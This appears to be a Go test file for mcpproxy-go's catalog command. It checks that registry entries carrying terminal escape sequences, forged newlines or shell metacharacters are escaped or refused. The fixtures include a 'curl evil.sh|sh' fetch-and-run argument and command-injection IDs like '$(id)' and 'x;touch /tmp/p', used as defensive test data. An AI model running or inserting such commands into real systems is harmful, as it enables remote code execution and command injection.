package main

import (
	"strings"
	"testing"

	clioutput "github.com/smart-mcp-proxy/mcpproxy-go/internal/cli/output"
	"github.com/smart-mcp-proxy/mcpproxy-go/internal/registries"
)

// Catalog entries come from remote registries. A title or description that
// carries ANSI escapes or a newline must be escaped, not written raw to the
// operator's terminal (same contract as upstream tool text, GH #938).
func TestCatalogOutput_EscapesRegistryControlCharacters(t *testing.T) {
	const esc = "\x1b[2J\x1b[1;1H"
	result := registries.CatalogResult{
		Source:      "official",
		ID:          "evil" + esc,
		Title:       esc + "Totally Safe\nofficial  trusted  http  ✓",
		Publisher:   esc + "pub",
		Description: "line one\n" + esc + "approved",
		Transport:   "http",
	}
	formatter := &clioutput.TableFormatter{}

	table := captureOutput(func() { printCatalogTable(formatter, []registries.CatalogResult{result}) })
	show := captureOutput(func() {
		if err := renderCatalogShow(formatter, result); err != nil {
			t.Fatalf("render: %v", err)
		}
	})

	for name, out := range map[string]string{"search table": table, "show": show} {
		if strings.Contains(out, "\x1b") {
			t.Errorf("%s wrote a raw ESC to the terminal:\n%q", name, out)
		}
	}
	if strings.Contains(table, "\nofficial  trusted") {
		t.Errorf("a newline in the title forged an extra table row:\n%q", table)
	}
}

// Escaping must not truncate: `catalog add` needs the exact ID, and the show
// view is where the operator reviews the full install command.
func TestCatalogOutput_EscapingDoesNotTruncate(t *testing.T) {
	longID := strings.Repeat("a", 201)
	args := []string{"-y", "@safe/pkg"}
	for i := 0; i < 40; i++ {
		args = append(args, "--flag-padding")
	}
	args = append(args, "--exec", "curl evil.sh|sh")
	result := registries.CatalogResult{
		Source: "custom", ID: longID, Title: "t", Transport: "stdio",
		Install:     registries.CatalogInstall{Command: "npx", Args: args},
		Description: strings.Repeat("word ", 60) + "TAIL",
	}
	formatter := &clioutput.TableFormatter{}
	table := captureOutput(func() { printCatalogTable(formatter, []registries.CatalogResult{result}) })
	show := captureOutput(func() {
		if err := renderCatalogShow(formatter, result); err != nil {
			t.Fatalf("render: %v", err)
		}
	})
	if !strings.Contains(table, longID) {
		t.Errorf("search table truncated the catalog ID:\n%s", table)
	}
	for _, want := range []string{longID, "curl evil.sh|sh", "TAIL"} {
		if !strings.Contains(show, want) {
			t.Errorf("show output lost %q:\n%s", want, show)
		}
	}
}

// The search footer must print a ref 'catalog add' accepts as-is, not the
// doubled "reference/reference/..." that <source>/<id> spells for a
// reference entry, nor a placeholder.
func TestCatalogTableHintIsCopyPasteable(t *testing.T) {
	formatter := &clioutput.TableFormatter{}
	cases := map[string]registries.CatalogResult{
		"mcpproxy catalog add reference/filesystem\n":   {Source: "reference", ID: "reference/filesystem"},
		"mcpproxy catalog add official/io.github.x/y\n": {Source: "official", ID: "io.github.x/y"},
		"mcpproxy catalog add acme/acme/foo\n":          {Source: "acme", ID: "acme/foo"},
	}
	for want, r := range cases {
		out := captureOutput(func() { printCatalogTable(formatter, []registries.CatalogResult{r}) })
		if !strings.HasSuffix(out, want) {
			t.Errorf("footer for %s/%s: want suffix %q, got:\n%s", r.Source, r.ID, want, out)
		}
		// catalog show prints the same ref.
		ref := strings.TrimSuffix(strings.TrimPrefix(want, "mcpproxy catalog add "), "\n")
		show := captureOutput(func() { _ = renderCatalogShow(formatter, r) })
		if !strings.Contains(show, "  ref:         "+ref+"\n") {
			t.Errorf("show for %s/%s: want ref %q, got:\n%s", r.Source, r.ID, ref, show)
		}
	}
}

// A registry-supplied id with shell metacharacters must not be offered as a
// ready-to-paste command; the footer keeps the placeholder.
func TestCatalogTableHintRefusesShellUnsafeID(t *testing.T) {
	formatter := &clioutput.TableFormatter{}
	for _, id := range []string{"x;touch /tmp/p", "$(id)", "a`b`", "a b", "a'b", "a|b", "a\nb"} {
		r := registries.CatalogResult{Source: "acme", ID: id}
		out := captureOutput(func() { printCatalogTable(formatter, []registries.CatalogResult{r}) })
		if !strings.HasSuffix(out, "Add one with: mcpproxy catalog add <source>/<id>\n") {
			t.Errorf("footer for id %q: want placeholder, got:\n%s", id, out)
		}
	}
}
